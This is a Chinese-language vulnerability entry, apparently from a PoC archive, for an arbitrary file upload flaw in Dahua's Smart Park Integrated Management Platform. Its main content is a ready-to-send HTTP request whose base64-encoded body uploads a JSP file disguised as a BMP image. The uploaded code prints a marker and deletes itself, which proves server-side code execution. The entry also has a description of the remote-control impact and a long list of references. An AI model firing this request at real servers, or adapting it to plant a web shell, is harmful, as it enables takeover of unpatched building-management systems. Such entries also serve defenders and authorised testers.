---
title: 大华智慧园区综合管理平台 /publishing/publishing/material/file/image 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-11-28'
poc: Public
language: http
source: https://gobysec.net/updates#Dahua
biupoc_url: https://poc.biu.life/ti/65xsz-8QW5Hdm6KbIokt-CKcY7Y06-2Tg9x91aSTrkoN5yNaGBSialUrJcaV5m47M4sjned4MvdhbpudtkiE75SovOC4fVZuMxgtXO5ikqbTgRqIEB8UNXBSr9mkXsieSWWg385XR8gY3QLCyxIX0i29Y243
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A4%A7%E5%8D%8E-%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-video-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664075.html
- https://stack.chaitin.com/vuldb/detail/d6279c89-3377-475d-b19b-ae75ca63e702
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://developer.aliyun.com/article/1333161
- https://blog.csdn.net/2201_75756681/article/details/135362302
- https://www.lmboke.com/archives/da-hua-zhi-hui-yuan-qu-zong-he-guan-li-ping-tai-ren-yi-wen-jian-shang-chuan-lou-dong
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0bitmap%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A4%A7%E5%8D%8E-%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-user_save.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.vulncheck.com/advisories/dahua-smart-park-integrated-management-platform-front-end-arbitrary-file-upload
---

# 大华智慧园区综合管理平台 /publishing/publishing/material/file/image 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/65xsz-8QW5Hdm6KbIokt-CKcY7Y06-2Tg9x91aSTrkoN5yNaGBSialUrJcaV5m47M4sjned4MvdhbpudtkiE75SovOC4fVZuMxgtXO5ikqbTgRqIEB8UNXBSr9mkXsieSWWg385XR8gY3QLCyxIX0i29Y243) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

大华智慧园区综合管理平台是一款用于智慧园区管理的综合系统。该平台的 /publishing/publishing/material/file/image 接口存在文件上传漏洞，攻击者可以通过上传特制的文件（如JSP文件），在服务器上执行恶意代码，从而实现远程控制。这可能导致敏感信息泄露、数据篡改以及系统被完全控制等严重后果。

## PoC

```http
POST /publishing/publishing/material/file/image HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=gzcukzwm

{{b64decode(LS1nemN1a3p3bQ0KQ29udGVudC1EaXNwb3NpdGlvbjogZm9ybS1kYXRhOyBuYW1lPSJmaWxlIjsgZmlsZW5hbWU9ImV0amd4ZHVmLmpzcCINCkNvbnRlbnQtVHlwZTogaW1hZ2UvYm1wDQoNCkJNtgAAAAAAAAA2AAAAKAAAAAoAAAAEAAAAAQAYAAAAAACAAAAAxA4AAMQOAAAAAAAAAAAAAGg2AWg2AWc1AGc1AGc1AGc1AGc1AGc1AGY3AWY3AQAAZzUAZzUAZzUAZzUAZzUAaDYBZzUAZzUAZjcBZjcBAABnNQBnNQBnNQFmNABnNQBoNgFnNQFmNABnNQBnNQAAAGg2AWg2AWg2Amc1AWc1AGc1AGY0AGY0AGc1AGc1AAAAPCVvdXQucHJpbnQoImtibGtteGd1Iik7bmV3IGphdmEuaW8uRmlsZShhcHBsaWNhdGlvbi5nZXRSZWFsUGF0aChyZXF1ZXN0LmdldFNlcnZsZXRQYXRoKCkpKS5kZWxldGUoKTslPg0KLS1nemN1a3p3bS0tDQo=)}}
```

独立文件：[`pocs/2025/2025_大华智慧园区综合管理平台-publishing-publishing-material-file-image-文件上传漏洞.http`](../../pocs/2025/2025_大华智慧园区综合管理平台-publishing-publishing-material-file-image-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dahua
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A4%A7%E5%8D%8E-%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-video-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664075.html
- https://stack.chaitin.com/vuldb/detail/d6279c89-3377-475d-b19b-ae75ca63e702
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://developer.aliyun.com/article/1333161
- https://blog.csdn.net/2201_75756681/article/details/135362302
- https://www.lmboke.com/archives/da-hua-zhi-hui-yuan-qu-zong-he-guan-li-ping-tai-ren-yi-wen-jian-shang-chuan-lou-dong
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0bitmap%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A4%A7%E5%8D%8E-%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-user_save.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.vulncheck.com/advisories/dahua-smart-park-integrated-management-platform-front-end-arbitrary-file-upload
